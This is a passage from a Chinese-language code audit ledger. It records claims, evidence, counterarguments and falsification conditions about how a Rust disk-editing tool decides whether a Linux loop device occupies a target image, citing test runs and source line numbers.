- 陈述：保证 P（仅限 loop 遍历的控制流分派方向）：在 `image_occupancy_source` 的 loop 遍历段（occupancy.rs:668-725），`Occupancy::Unknown` 不会被误接进跳过 `continue` 分支：`read_dir` 条目错误或 `loop/` 目录 `try_exists` 报错均返回 `Unknown`（670-675、681-685 行）；节点打开后 `LoopBacking::Unbound`（`ENXIO`）直接 `continue`（688 行）；`LoopBacking::Identity(dev, ino)` 仅在 `!same_file_identity`（纯 `target == backing`，795-797 行）时 `continue`，身份等于目标时落入后续 swap/holders/绑定检查并在 `allow_dm=false` 时返回 `Used`（756-759 行）；`Status` 错误直接返回 `Unknown`（696-704 行）。节点不可打开回退段中，`LoopFallback::Unbound` 才 `continue`（708 行），`LoopFallback::Identity` 仅在身份不等时 `continue`（709-712 行），`LoopFallback::Unknown` 一律返回 `Occupancy::Unknown`（714-723 行）。
- 证据：
  - read · src/platform/linux/occupancy.rs:670 · 「Ok(entry) => entry,」
  - read · src/platform/linux/occupancy.rs:696 · 「Err(LoopBackingError::Status(error)) => {」
  - read · src/platform/linux/occupancy.rs:714 · 「LoopFallback::Unknown(reason) => {」
- 反方：最强反方：控制流分支方向本身确实没有把 `Unknown` 接到 `continue` 上，但决定进入哪个 `LoopFallback` 变体的上游输入（`observe_backing` 给出的身份与 `replaceable`）已被 C-002/C-007 证明可被错误地构造成 `Identity(其它身份)`——此时 709-712 行“按设计跳过不同身份”的分派会忠实地执行错误排除。故本条只证明分派臂无误连，不构成对回退整体安全性的否定发现撤回。
- 推翻条件：若把 714-723 行的 `LoopFallback::Unknown` 分支改为 `continue`，或将 689-694/709-712 行的身份比较反转导致目标身份相等时 `continue` 跳过，则本控制流 negative 被推翻。
- 挂根：无
- 记录者：主审

### C-018 · negative · active
- 所属格：S-012
- 陈述：保证 P（测试层钉住的性质）：在假 sysfs 与注入 `read_loop_identity` 接缝下，测试 `an_unopenable_loop_with_a_replaceable_backing_path_is_unknown_not_idle`（occupancy.rs:1632-1660）证明：当 `backing_file` 非空且解析出的文件位于当前 euid 拥有的临时目录链（`Replaceable`）时，即使文件确实存在且不是目标，`image_occupancy_with` 也返回 `Occupancy::Unknown` 而非 `Idle`（1656-1659 行断言 `matches!(occupancy, Occupancy::Unknown { .. })`）。相邻测试 `a_loop_with_the_target_file_identity_is_used`（1664-1698）证明：注入内核 `LoopBacking::Identity` 等于目标时返回 `Used` 且 evidence 含 `loop7`（1684-1687 行），而同一 loop 身份相对另一文件 `other` 判 `Idle`（1691-1697 行）。主审实测 `cargo test --offline --lib occupancy` 42/42 通过（exit 0）。
- 证据：
  - read · src/platform/linux/occupancy.rs:1636 · 「std::fs::create_dir_all(loop_node.join("loop")).expect("loop sysfs 可建立");」
  - read · src/platform/linux/occupancy.rs:1664 · 「fn a_loop_with_the_target_file_identity_is_used() {」
  - read · src/platform/linux/occupancy.rs:1696 · 「Occupancy::Idle」
  - run · `cargo test --offline --lib occupancy` · exit 0 · 实测 exit 0：42 passed; 0 failed, 0 ignored（含回退、符号链接、FIFO、NonReplaceable 跳过对照与 Status 错误不回退测试）。
- 反方：最强反方：第一个测试的 `Unknown` 是因为临时目录归当前用户所有必判 `Replaceable`，并不证明“祖先不可操纵但 backing 身份被伪造/换名”时也会返回 `Unknown`（后者由 NonReplaceable 分支放行，见 C-007）；第二个测试注入的是 `Ok(LoopBacking::Identity)` 主路径，完全绕开节点不可打开的回退链。
- 推翻条件：若 `Replaceable` 路径在 `image_occupancy_source` 中被改成返回 `Idle` 而不是 `Unknown(PathReplaceable)`，1632-1660 测试将失败。
- 挂根：无
- 记录者：主审

### C-019 · negative · active
- 所属格：S-013
- 陈述：保证 P（主路径与 Status 错误优先级的单元测试证据）：`loop_kernel_identity_matches_even_when_backing_path_is_stale`（occupancy.rs:1702-1742）钉住：节点可打开且 `LOOP_GET_STATUS64` 给出的 `(dev, ino)` 等于目标时，即使 sysfs `backing_file` 写的是陈旧路径 `/deleted/or/renamed/backing.img` 也判 `Used`（1719-1723 行），而注入不同身份 `identity.0 ^ 1` 时判 `Idle`（1725-1731 行），注入 `Status(EPERM)` 时判 `Unknown`（1733-1741 行）。紧随其后的 `loop_status_errors_return_unknown_without_consulting_sysfs` 在格内覆盖循环起点与缺失 `backing_file` 布局（1746-1765 行，函数体后续 1766-1786 行断言 `EPERM`/`ENOTTY`/`EIO` 下 `why` 含 `loop0` 且不含 `backing_file`，且空 `backing_file` 也不洗成 `Idle`）。这为主路径“内核 ioctl 事实优先于 sysfs 文本”提供了回归保护。
- 证据：
  - read · src/platform/linux/occupancy.rs:1705 · 「let loop_node = sysfs.join("block/loop9");」
  - read · src/platform/linux/occupancy.rs:1735 · 「Err(LoopBackingError::Status(io::Error::from_raw_os_error(」
  - read · src/platform/linux/occupancy.rs:1760 · 「let occupancy = image_occupancy_with(&sysfs, &swaps, &image, identity, false, |_| {」
  - run · `cargo test --offline --lib occupancy` · exit 0 · 实测 exit 0：42 passed; 0 failed, 0 ignored（含回退、符号链接、FIFO、NonReplaceable 跳过对照与 Status 错误不回退测试）。
- 反方：最强反方：测试全部通过闭包注入 `read_loop_identity` 的返回变体，没有真实打开块设备节点或执行 `LOOP_GET_STATUS64` ioctl，也没有把 `EPERM` 与 `ENXIO` 在内核驱动层的真实返回条件做对照；它证明的是 `image_occupancy_with` 消费这两个分支时不混用，不证明真实内核在所有配置下都对未绑定 loop 返回 `ENXIO`。
- 推翻条件：若生产代码把 `LoopBackingError::Status` 也送入 `observe_backing` 回退（例如 `ENXIO` 以外错误也去读 `backing_file` 并跳过），1746-1788 测试会因原因字符串或 `Idle` 断言而失败（需区分两个不变量：1766-1768 行的 `let Occupancy::Unknown` 匹配确实钉住了 Status 错误不得跳过或返回 Idle/Used；但 1769-1773 行仅断言 `why` 文案含 `loop0` 且不含 `backing_file` 子串，C-008 变异 B 恰恰就是在同一 Status 分支内插入丢弃结果的 `observe_backing` 调用且 1769-1773 断言全绿存活，证明“不调用 sysfs 观测”这一点未被现有测试钉住——C-003 的不回退保证来自 occupancy.rs:706 唯一调用点与 696-704 分支源码阅读，而非这组文案断言）。
- 挂根：无
- 记录者：主审

### C-020 · boundary · active
- 所属格：S-015
- 陈述：边界界定（测试 `only_node_unopenable_falls_back_to_sysfs_backing_observation` 后半段 1831-1874 行能证明什么、在哪终止）：本段在真实 `observe_sysfs_backing`（经 `image_occupancy_with` 默认闭包，602 行）+ 注入 `NodeUnopenable` 的组合下，实测覆盖了：(1) 非空 `backing_file` 指向目标自身（绝对路径、无尾随换行）时返回 `Used`（1831-1839 行）；(2) 指向不存在路径时返回原因无连续双空格的 `Unknown`（1841-1848 行）；(3) 指向临时根下另一普通文件（目录归当前 euid，`Replaceable`）时返回干净 `Unknown`（1849-1855 行）；(4) `read_loop_identity` 返回 `Ok(LoopBacking::Unbound)`（`ENXIO`）时，无论 `backing_file` 缺失还是非空都返回 `Idle`（1857-1873 行，证明 ENXIO 分支不消费 sysfs 文本）。边界终止处：该测试目录链恒为 `Replaceable`，未覆盖 `NonReplaceable` 真实目录链上的回退跳过，也不覆盖文件名含尾随换行或 ` (deleted)` 字面的非空 `backing_file` 解析。
- 证据：
  - read · src/platform/linux/occupancy.rs:1835 · 「probe_unopenable(io::ErrorKind::PermissionDenied),」
  - read · src/platform/linux/occupancy.rs:1868 · 「image_occupancy_with(&sysfs, &swaps, &image, identity, false, |_| {」
  - read · src/platform/linux/occupancy.rs:1891 · 「link.to_string_lossy().as_bytes(),」
  - run · `cargo test --offline --lib occupancy` · exit 0 · 实测 exit 0：42 passed; 0 failed, 0 ignored（含回退、符号链接、FIFO、NonReplaceable 跳过对照与 Status 错误不回退测试）。
- 反方：最强反方：测试名容易让人以为“只有节点打不开才回退”的全部组合都已测完，但 1824-1828 行的空文件 `Idle` 用例和 1857-1873 行的 ENXIO 用例都是字符串/变体级干净样本，且本机默认测试以 root（uid=0）运行时临时目录祖先含 `/tmp`（1777）与 `/`（root 0755）——root 的 `euid == 0` 使 `path_chain_manipulability` 恒判 `Replaceable`（loop_backing.rs:59），因此本段在 root 下更不可能走到 `NonReplaceable` 分支，边界判断成立且不能外推。
- 推翻条件：若本段测试中出现任一以非当前 euid 拥有且无写权限祖先目录为链、断言走 `NonReplaceable` 跳过的用例，则“本段未覆盖 NonReplaceable 真实链”的边界陈述需收窄。
- 挂根：无
- 记录者：主审

### C-021 · negative · active
- 所属格：S-016
- 陈述：保证 P：在本机默认测试套件实测通过的范围内，回退路径采集对三类伪装/异常承载输入失败关闭为 `IdentityUnresolved` 并传导为 `Occupancy::Unknown`（不解析到伪装目标的身份再排除 loop）：(a) 末段是指向另一文件的符号链接——`O_NOFOLLOW` 使打开失败，`observe_backing_path_identity(&link)` 返回 `IdentityUnresolved`，且完整 `image_occupancy_with` 回退链返回 `Occupancy::Unknown`（occupancy.rs:1897-1911 行断言）；(b) 相对路径（`relative-backing.img`，非绝对路径）直接返回 `IdentityUnresolved`（1934-1937 行）；(c) FIFO 非普通文件/块设备——以 `O_NONBLOCK` 打开后用文件类型检查拒绝并返回 `IdentityUnresolved`（1964-1972 行，其 mkfifo 与 writer 线程建立在格内 1945-1955 行）。普通文件对照用例（1916-1928 行）确认返回 `IdentityResolved` 且 `replaceable` 如实反映临时目录可替换性，排除“所有路径一律 IdentityUnresolved”的假通过。
- 证据：
  - read · src/platform/linux/occupancy.rs:1900 · 「UnopenableLoopBacking::IdentityUnresolved」
  - read · src/platform/linux/occupancy.rs:1926 · 「replaceable: PathReplaceability::Replaceable,」
  - read · src/platform/linux/occupancy.rs:1955 · 「let cp = CString::new(writer_fifo.as_os_str().as_bytes()).expect("路径无 NUL");」
  - run · `cargo test --offline --lib occupancy` · exit 0 · 实测 exit 0：42 passed; 0 failed, 0 ignored（含回退、符号链接、FIFO、NonReplaceable 跳过对照与 Status 错误不回退测试）。
- 反方：最强反方：末段 `O_NOFOLLOW` 只保护路径最后一级，不保护中间祖先目录分量中的符号链接（中间分量符号链接由内核 `open` 正常跟随，之后靠 `path_chain_manipulability` 对 `p.ancestors()` 的检查兜底；若跟随到的真实目录链被误判不可操纵，仍受 C-002/C-007 M3/M4 前提影响）。另外 FIFO 测试用 `elapsed < 120ms`（1973-1975 行）对比 writer 固定 sleep 150ms 验证未阻塞，在严重调度饥饿下理论上可能因 wall-clock 停顿出现 flaky，但本次与全量运行均稳定通过。 补充边界（回应冷读核对）：1916-1928 行普通文件对照仅用于证明本函数并非“对一切路径恒返回 `IdentityUnresolved`”的平凡实现，不证明 `lstat` 复查逻辑有效（后者缺口已由 C-008 变异 A 独立证实）；FIFO 的不阻塞/拒绝断言（1964-1975 行）虽跨到 S-017 格，但其内容与代码 526-528 行类型过滤一致，本格 basis 已另由完全落在格内的 C-031 承担。
- 推翻条件：若同时去掉 `observe_backing_path_identity` 末段 `O_NOFOLLOW`（occupancy.rs:519）与 534 行的 `lstat_now.file_type().is_symlink()` 检查（仅去掉 `O_NOFOLLOW` 时，534 行的末段 lstat symlink 检查仍会拦截并返回 `IdentityUnresolved`，符号链接测试不会失败——单层防御有冗余），则末段符号链接会穿透到 `other` 并因 lstat 一致性或测试断言失败；或删掉 526-528 行的文件类型检查（在保留 `O_NONBLOCK` 的前提下，FIFO 仍立即非阻塞打开并因 `fd_meta` 取得 FIFO 的 dev/ino 而返回 `IdentityResolved`，使 1968-1972 行 `obs == IdentityUnresolved` 的相等断言失败——而非因阻塞超时而失败），则本 negative 被推翻。
- 挂根：无
- 记录者：主审

### C-022 · negative · active
- 所属格：S-017
- 陈述：保证 P（跳过臂非空测的对照测试证据）：`unopenable_loop_with_nonreplaceable_different_backing_is_skipped_to_idle`（occupancy.rs:1981-2037）直接调用 `image_occupancy_source` 并注入 `observe_backing` 闭包返回 `IdentityResolved { dev: other_meta.dev(), ino: other_meta.ino(), replaceable }`，同时用 `Cell` 计数断言 `observe_calls.get() == 1`（2019-2023 行），确保 `sysfs/block/loop9/loop` 确实被枚举并触发了回退观测。测试对照断言：仅当 `replaceable` 注入为 `PathReplaceability::NonReplaceable` 时返回 `Occupancy::Idle`（2027-2031 行），改为 `Replaceable` 时返回 `Occupancy::Unknown`（2032-2036 行）。这证明生产遍历循环里的“不同身份 + NonReplaceable → 跳过该 loop → 无其它占用来源时 Idle”分派臂真实存在且被测试执行到，不是空循环或默认 `Idle` 造成的假象。
- 证据：
  - read · src/platform/linux/occupancy.rs:1981 · 「fn unopenable_loop_with_nonreplaceable_different_backing_is_skipped_to_idle() {」
  - read · src/platform/linux/occupancy.rs:1997 · 「let occupancy = image_occupancy_source(」
  - read · src/platform/linux/occupancy.rs:2029 · 「matches!(idle_case, Occupancy::Idle),」
  - run · `cargo test --offline --lib occupancy` · exit 0 · 实测 exit 0：42 passed; 0 failed, 0 ignored（含回退、符号链接、FIFO、NonReplaceable 跳过对照与 Status 错误不回退测试）。
- 反方：最强反方：该测试之所以能稳定判 `Idle`，恰恰因为它把 `NonReplaceable` 作为黑盒输入直接塞给策略层，完全绕开了 `path_chain_manipulability` 与 `libc::access`（也绕开了 sysfs 字符串解析，直接给元数据里的 dev/ino）。所以它证明了跳过臂“按输入执行”，却证明不了真实目录链可操纵性判定的正确性——真实输入层的误判已由 C-002 与 C-007 分别证伪。格尾 2040-2045 行属于下一个块设备 holders 测试夹具，未用于支撑本结论。
- 推翻条件：若把 `image_occupancy_source` 709-712 行改为对 `LoopFallback::Identity` 一律 `return Ok(Occupancy::Unknown ...)`（即取消 NonReplaceable 异身份跳过臂），2027-2031 行 `idle_case` 断言会失败。
- 挂根：无
- 记录者：主审

### C-023 · boundary · active
- 所属格：S-019
- 陈述：文档契约与验证范围边界（`docs/en/internals.md:165-191`）：第 171 行对 loop 回退触发条件的描述与生产实现 occupancy.rs:478-485、687-705 一致——先在节点上查 `LOOP_GET_STATUS64`，`ENXIO` 不读 sysfs 直接跳过，已打开节点上其它状态错误立即 `Unknown` 不走 sysfs，只有节点打不开才读 `loop/backing_file` 且空值判未绑定。第 185-187 行验证范围表明确区分了证据等级：185 行把 loop 回退覆盖列为单元/内存替身/临时文件目录测试（原文“These are unit, in-memory-double and temporary-regular-file/directory tests, not evidence from real loops, mounts, hidepid or LVM.”），186 行把真实 loop ioctl、backing 改名/删除、非 root 用户的 loop 节点权限等明确列在 `not exercised at runtime`——这部分文档如实交代了运行时证据边界，没有把单元测试夸大为真实 loop 验证。边界终止处：171 与 187 行把排除条件写成“only a non-symlink identity verified on a user-unmanipulable directory chain”/“verified different identity on a user-unmanipulable directory chain”，该表述承诺了“被核实的身份”即可排除 loop，但“目录链不可操纵”与“核实身份”的实际判据分别是 `libc::access`（real 凭据）和重开路径 `fstat`（非内核 backing 句柄），这两个环节分别被 C-002 与 C-007 越过；故文档描述的是设计规则而非当前实现已兑现的安全不变量。
- 证据：
  - read · docs/en/internals.md:171 · 「`ENXIO` proves it is unbound and skips it without reading sysfs」
  - read · docs/en/internals.md:185 · 「These are unit, in-memory-double and temporary-regular-file/directory tests, not evidence from real loops, mounts, hidepid or LVM.」
  - read · docs/en/internals.md:186 · 「not exercised at runtime」
- 反方：最强反方：171 行写的是“handled only by the unopenable-loop fallback rule stated in the occupancy boundary above”，属于引用上层规则而非独立给出实现细节；如果读者把“verified”理解成代码当前做的 fstat+lstat 比对而非与内核 backing inode 的一致性，单看措辞不算公然撒谎——但作为向用户承诺写安全边界的文档，它未提示 real-uid `access` 与路径换行/deleted/命名空间差异这两个已证实的失效通道。
- 推翻条件：若代码修复 C-002（改用 `faccessat` + `AT_EACCESS` 或有效能力一致的权限判定）与 C-007（不再把重开路径身份当作内核 backing 身份排除 loop 的充分证据，或建立与内核 backing 句柄的直接绑定核对），则 171/187 行的规则陈述与实现重新对齐。
- 挂根：无
- 记录者：主审

### C-024 · boundary · active
- 所属格：S-020
- 陈述：中文占用边界段（`docs/zh/internals.md:33-35`）的适用边界：本段新增的回退规则句（“只有 loop 节点本身无法打开……”起至“与目标身份一致即判定该 loop 绑定本目标”止）与英文 `docs/en/internals.md:35` 对应句在主干分支上对应（非 `ENXIO` 状态错误 `Unknown` 且不查 sysfs；可读空 `backing_file` 证未绑定；绝对路径 + 末段 `O_NOFOLLOW` + 句柄 `fstat` 取身份；不同身份且链不可操纵才排除 loop），但文档把祖先可操纵/检查失败写成平铺直叙的“就给出 `Unknown`”，未明说后句“与目标身份一致即判定该 loop 绑定本目标”会优先于该 `Unknown` 分句——代码 loop_backing.rs:118 在 `(dev,ino)==target` 时无视 `replaceable`（含 `Unknown`/`Replaceable`）短路返回 `Identity(target)`，在 `allow_dm=false` 下进入 `Used` 判定而非 `Unknown`（`allow_dm=true` 下还可能走 DM-only holders 豁免），文档“与目标身份一致即……”的收尾只隐含这一优先级，未交代其覆盖前面列举的 `Unknown` 条件。边界：该段声称“内核 `access(W_OK)`（含 ACL）判本进程可写”即代表现进程可写，未指明 `access` 使用 real uid/gid 且不受有效能力修正（实现 occupancy.rs:565 正是 `libc::access`，C-002 已实测 ruid/gid 与 euid 不一致时误判 `NonReplaceable`），且代码把 `EROFS`（只读挂载失败）也归入 `NotWritable` 而非祖先检查失败 `Unknown`，在存在 `rw` 别名挂载时可假判 `NonReplaceable`（C-028，AT_EACCESS 亦不能消除）；同时“身份取自该句柄的 `fstat`”后面紧接的“已核实身份”未说明是重开路径的句柄而非内核 loop backing 句柄（C-007）。此外本行基线继承的“遍历每个可读的挂载命名空间”等旧表述存在失真（C-010，非本提交新引入）。因此本段文字陈述的是规则设计意图，不能当作实现已满足该安全契约的证据。
- 证据：
  - read · docs/zh/internals.md:33 · 「## 占用边界」
  - read · docs/zh/internals.md:35 · 「只有 loop 节点本身无法打开」
- 反方：最强反方：手册/内部设计文档常按“规则应如何”写而非列出所有实现 bug；在 ruid==euid 且无有效能力裁剪的常见桌面/服务器非 root 运行方式下，`access(W_OK)` 与有效用户可写性基本一致，此时该段措辞对大多数普通用户成立——但涉及 setuid/包装器/能力环境或绑定 loop 的宿主 root 服务场景时该前提即破裂，属于安全相关边界失真。
- 推翻条件：若实现改用有效凭据检查（`faccessat(AT_FDCWD, ..., AT_EACCESS)` 或等价能力感知检查）并解决重开路径与内核 backing inode 的一致性核对，或文档明确改写为按 real uid 判定并列出回退信任限制，则本边界所指落差消除。
- 挂根：无
- 记录者：主审

### C-025 · boundary · active
- 所属格：S-021
- 陈述：中文工具行为与验证范围段（`docs/zh/internals.md:165-191`）的双语一致性与承诺边界：第 171 行与英文 `en:171` 对应，准确写明“`ENXIO` 证明未绑定并不查 sysfs 直接跳过”“已打开节点上的其它 `LOOP_GET_STATUS64` 失败立即给出 `Unknown`，不做 sysfs 回退”“只有无法打开的 loop 节点才回退读取 sysfs”，该触发规则与代码 occupancy.rs:687-705 一致。第 185-187 行与英文验证范围表三行结构一一对应，且 185 行末句“这些是单元、内存替身与临时普通文件/目录测试，不是真实 loop、挂载、hidepid 或 LVM 运行证据”和 186 行“未做运行时验证”清单如实限定了测试证据等级，与主审在本机默认套件跑通的测试性质相符。边界：zh:171 与 zh:187 的“只有非符号链接身份且目录链经核实用户不可操纵时才可排除此 loop”与英文同句一样，其“用户不可操纵”依赖 `libc::access`（real 凭据，C-002）、“非符号链接身份”来自路径重开 `fstat`（C-007 M1-M4 可使解析身份偏离内核 backing inode），故这两行给出的排除充分条件强于实现实际能保证的条件。双语段落数同步与标记一致性由全量测试（含 `tests/declarations.rs` 等门禁）通过佐证。
- 证据：
  - read · docs/zh/internals.md:171 · 「只有无法打开的 loop 节点才回退读取 sysfs」
  - read · docs/zh/internals.md:185 · 「这些是单元、内存替身与临时普通文件/目录测试，不是真实 loop、挂载、hidepid 或 LVM 运行证据。」
  - read · docs/zh/internals.md:186 · 「未做运行时验证」
  - run · `cargo test --workspace --all-targets --all-features` · exit 0 · 干净现场重跑实测 exit 0，日志中所有 test result 均为 ok（含 lib 805 项、集成测试与双语/声明静态门禁），日志存档于 /tmp/diskedit-audit-scaffold/full-test-rerun.log。
- 反方：最强反方：zh:171 和 zh:187 已经用“给出 Unknown”“符号链接……给出 Unknown”把可确认性不足导向保守分支，单看文档内部逻辑是自洽的；问题不在文档内部自相矛盾，而在于文档信任了底层两个并不可靠的原语（real-uid `access` 与路径重开身份）。若只读文档不看 C-002/C-007 的实测，读者不会发现这个落差。
- 推翻条件：若 C-002 与 C-007 在代码层被修复并经独立复现转为绿（原绕过不再返回 Idle），或中文段同步补充这两项回退信任限制，则本结论所述“文档排除条件强于实现保证”不再成立。
- 挂根：无
- 记录者：主审

### C-026 · negative · active
- 所属格：S-022
- 陈述：保证 P：在写准入归一点 `UsageReading::of`（`src/app/decide/admission/usage.rs:33-44`）中，只有 `Occupancy::Idle` 被映射为 `UsageReading::Idle`（35 行），`Occupancy::Unknown { why }` 被显式映射为 `Self::Unknown(why.clone())`（42 行）；`UsageReading::admits`（47-49 行）只对 `matches!(self, Self::Idle)` 返回 `true`。注释（3-6、17-18 行）说明判定层与写前复核 `preflight::verify_occupancy` 共用这一分类函数，主审另核 preflight.rs:1180-1205（C-005）确认重探 `Unknown` 在写前同样被拒绝。因此上游若诚实地返回 `Occupancy::Unknown`（例如 C-003 的非 `ENXIO` ioctl 失败、C-004 的回退 `LoopFallback::Unknown`），在准入归一层不会被折叠为空闲放行。
- 证据：
  - read · src/app/decide/admission/usage.rs:35 · 「Occupancy::Idle => Self::Idle,」
  - read · src/app/decide/admission/usage.rs:42 · 「Occupancy::Unknown { why } => Self::Unknown(why.clone()),」
  - read · src/app/decide/admission/usage.rs:48 · 「matches!(self, Self::Idle)」
- 反方：最强反方：这是典型的“最后一道闸门方向正确，但上游喂进来的是假 `Idle`”格局——`UsageReading::of` 完全信任传入的 `Occupancy` 枚举值；C-002 与 C-007 已在回退上游把实际仍被绑定的目标构造出 `Occupancy::Idle`，到了 35 行就被合法地映射为 `Self::Idle` 并通过 `admits()`。故本 negative 不能用来缓解 C-002/C-007 的严重性。
- 推翻条件：若在 `UsageReading::of` 的 match 中把 `Occupancy::Unknown` 分支并入 `Self::Idle`（或将 `admits` 改为 `!matches!(self, Self::Occupied(_))`），则 `Unknown` 会被放行、本结论立即被推翻。
- 挂根：无
- 记录者：主审

### C-027 · negative · active
- 所属格：S-005
- 陈述：保证 P：本提交新增的 core 纯策略模块 `pub mod loop_backing;` 与改动后的 Linux 占用代码没有破坏 CI 矩阵中三个交叉目标的编译边界。主审按 `.github/workflows/tests.yml:45-51` 列出的目标安装 `rust-std` 后在本机实际执行 `cargo check --offline --workspace --target <t> --all-targets --all-features`（`-t` 分别为 `x86_64-unknown-linux-musl`、`x86_64-pc-windows-msvc`、`aarch64-apple-darwin`），三条命令均 exit 0（`Finished` dev profile），覆盖 `--all-targets` 的 lib/bin/tests 编译单元。同时对三目标运行 CI 同形 `cargo clippy --offline --workspace --target <t> --all-targets --all-features -- -D warnings` 均 exit 101，但逐一核对诊断位置：musl 仅报 `occupancy.rs:372-374` 同型 as u64 与 `filesystem/mod.rs:1813` `drop_non_drop`；Windows 仅报 `filesystem/mod.rs:1813` 与未改文件 `tests/process_surface.rs:58,90` 布尔简化；macOS 仅报 `filesystem/mod.rs:1813`。这些位置均不在本提交 diff 修改行内（diff 在 occupancy.rs 生产代码的 hunk 最早为 488 行，372-374 未动），属工具链 clippy 1.92.0 下基线既有的 lint 项，未发现本提交引入的跨平台编译错误。
- 证据：
  - read · crates/core/src/policy/mod.rs:4 · 「pub mod loop_backing;」
  - run · `cargo clippy --offline --workspace --target x86_64-unknown-linux-musl --all-targets --all-features -- -D warnings` · exit 101 · clippy 1.92.0 报 4 处既有 lint：occupancy.rs:372,373,374 unnecessary_cast（不在本提交 diff 行内）与 filesystem/mod.rs:1813 drop_non_drop；无新增 cfg/导入/类型错误。
  - run · `cargo clippy --offline --workspace --target x86_64-pc-windows-msvc --all-targets --all-features -- -D warnings` · exit 101 · 实测 exit 101：仅 filesystem/mod.rs:1813 drop_non_drop 与未改文件 tests/process_surface.rs:58,90 布尔简化；无本提交 diff 行或 cfg 编译错误。
  - run · `cargo clippy --offline --workspace --target aarch64-apple-darwin --all-targets --all-features -- -D warnings` · exit 101 · 实测 exit 101：仅 filesystem/mod.rs:1813 drop_non_drop；无本提交 diff 行或 cfg 编译错误。
  - run · `cargo check --offline --workspace --target x86_64-unknown-linux-musl --all-targets --all-features` · exit 0 · 实测 exit 0（首次全量交叉编译 30.69s 后 Finished dev profile，日志 /tmp/diskedit-audit-scaffold/check-x86_64-unknown-linux-musl.log 末行 `Finished`，独立文件确认存在）。
  - run · `cargo check --offline --workspace --target x86_64-pc-windows-msvc --all-targets --all-features` · exit 0 · 实测 exit 0（首次交叉编译 30.22s Finished，日志 /tmp/diskedit-audit-scaffold/check-x86_64-pc-windows-msvc.log 存在，后复跑 Finished 0.02s）。
  - run · `cargo check --offline --workspace --target aarch64-apple-darwin --all-targets --all-features` · exit 0 · 实测 exit 0（首次交叉编译 23.45s Finished，日志 /tmp/diskedit-audit-scaffold/check-aarch64-apple-darwin.log 存在，后复跑 Finished 0.02s）。
- 反方：最强反方：`cargo check` 不链接最终二进制，且 `cargo clippy` 因上述基线 lint 返回非零（101）——因此不能声称“CI 跨平台 clippy 门禁通过”，只能声称三目标的 Rust 编译检查（含 cfg 分支类型与导入解析）通过、clippy 失败项归因于未改代码上的既有 lint；macOS/Windows 实机运行与链接产物仍未验证。
- 推翻条件：若在干净目标目录重跑上述任一 `cargo check --target <t> --all-targets --all-features` 返回非零，或 clippy 日志中出现指向 `loop_backing.rs`、本提交新增行或新改 cfg 分支的错误诊断，则本结论不成立。
- 挂根：无
- 记录者：主审

### C-029 · negative · active
- 所属格：S-001
- 陈述：保证 P：在 `crates/core/src/policy/loop_backing.rs:1-80` 本格范围内，(1) `PathReplaceability` 把 `NonReplaceable`、`Replaceable`、`Unknown` 定义为三个独立枚举变体，`UnopenableLoopBacking` 区分 `AttributeUnreadable`、`Unbound`、`IdentityResolved{dev,ino,replaceable}` 与 `IdentityUnresolved`，`LoopFallback` 区分 `Unbound`、带身份的 `Identity(u64,u64)` 与 `Unknown(LoopUnknownReason)`（13-30 行），类型形状上没有把“未绑定”与“身份解析成功”合并成一个变体；(2) 本格内的 `directory_entry_manipulable`（54-67 行）纯函数对输入映射保守：仅当 `euid == 0` 或 `dir_uid == euid` 时无条件 `Some(true)`（属主可 chmod 加写），其余输入下 `Writable` 给 `Some(true)`、`NotWritable` 给 `Some(false)`、`Error` 给 `None`（不给 `Some(false)`）；(3) `LoopUnknownReason::phrase`（70-80 行）四个分支都返回非空英文原因串。本格 6 个 core 单测中涉及该纯函数映射的断言实测通过（`cargo test --offline -p diskedit-core loop_backing` 6/6 exit 0）。
- 证据：
  - read · crates/core/src/policy/loop_backing.rs:15 · 「Unbound,」
  - read · crates/core/src/policy/loop_backing.rs:45 · 「NotWritable,」
  - read · crates/core/src/policy/loop_backing.rs:59 · 「if euid == 0 || dir_uid == euid {」
  - read · crates/core/src/policy/loop_backing.rs:72 · 「"sysfs backing_file cannot be read",」
  - run · `cargo test --offline -p diskedit-core loop_backing -- --nocapture` · exit 0 · 实测 exit 0：6 passed; 0 failed（含 ancestor_manipulability 五组输入精确断言）。
- 反方：最强反方：本格函数签名用参数名 `euid` 接收调用方传入的 uid，并在 59 行拿它与 `dir_uid` 比较——这只能约束 `directory_entry_manipulable` 的内部比较逻辑；生产调用方 `path_chain_manipulability` 实际把 `libc::geteuid()` 传给 `euid` 参数、却喂入按 real uid/gid 检查出的 `AncestorAccess`（C-002），以及把 `EROFS` 归入 `NotWritable`（新 finding C-028）。因此本 negative 只证明本格纯函数的类型区分与输入映射方向，不为其上层采集的输入真实性背书。
- 推翻条件：若 `directory_entry_manipulable` 在 `dir_uid != euid && euid != 0 && access == AncestorAccess::Error` 时返回 `Some(false)`，或 `LoopFallback` 类型中不再区分 `Unbound` 与 `Identity`，则本结论被推翻。
- 挂根：无
- 记录者：主审

### C-030 · boundary · active
- 所属格：S-014
- 陈述：本格（occupancy.rs:1766-1830）测试断言的覆盖边界界定：保证 P 是“这些断言能钉住什么、在哪终止”。(1) 1766-1774 行对 `EPERM`/`ENOTTY`/`EIO` 注入 `Status` 错误的循环断言只检查三件事：返回 `Occupancy::Unknown`（`let Occupancy::Unknown { why } = occupancy else { panic! }`）、`why` 含 `loop0`（1771 行）、`why` 不含子串 `backing_file`（1770-1773 行）；它确实钉住了“Status 错误不得返回 Idle/Used 或被跳过”，但没有对 `observe_backing` 的调用次数做计数断言，因此钉不住“代码执行期间完全不调用 sysfs 观测”（C-008 变异 B 在该 Status 分支插入丢弃结果的 `observe_backing` 后本测试依然全绿）。(2) 1792-1795 行 `assert_clean_unknown` 只检查 `why` 不含连续两个空格（格式检查），不核 `Unknown` 的语义原因是否准确。(3) 1819-1828 行（在真实 `observe_sysfs_backing` 读假 sysfs 文件 + 注入 `NodeUnopenable` 下）确实实测钉住：缺 `backing_file` 属性时判干净 `Unknown`（1819-1822 行），而空 `backing_file`（`b"\n"`）在 `NotFound` 与 `PermissionDenied` 两种节点不可打开错误下都返回 `Occupancy::Idle`（1823-1828 行）。
- 证据：
  - read · src/platform/linux/occupancy.rs:1769 · 「assert!(why.contains("loop0"), "{why}");」
  - read · src/platform/linux/occupancy.rs:1794 · 「return !why.contains("  ");」
  - read · src/platform/linux/occupancy.rs:1820 · 「assert_clean_unknown(probe_unopenable(io::ErrorKind::PermissionDenied)),」
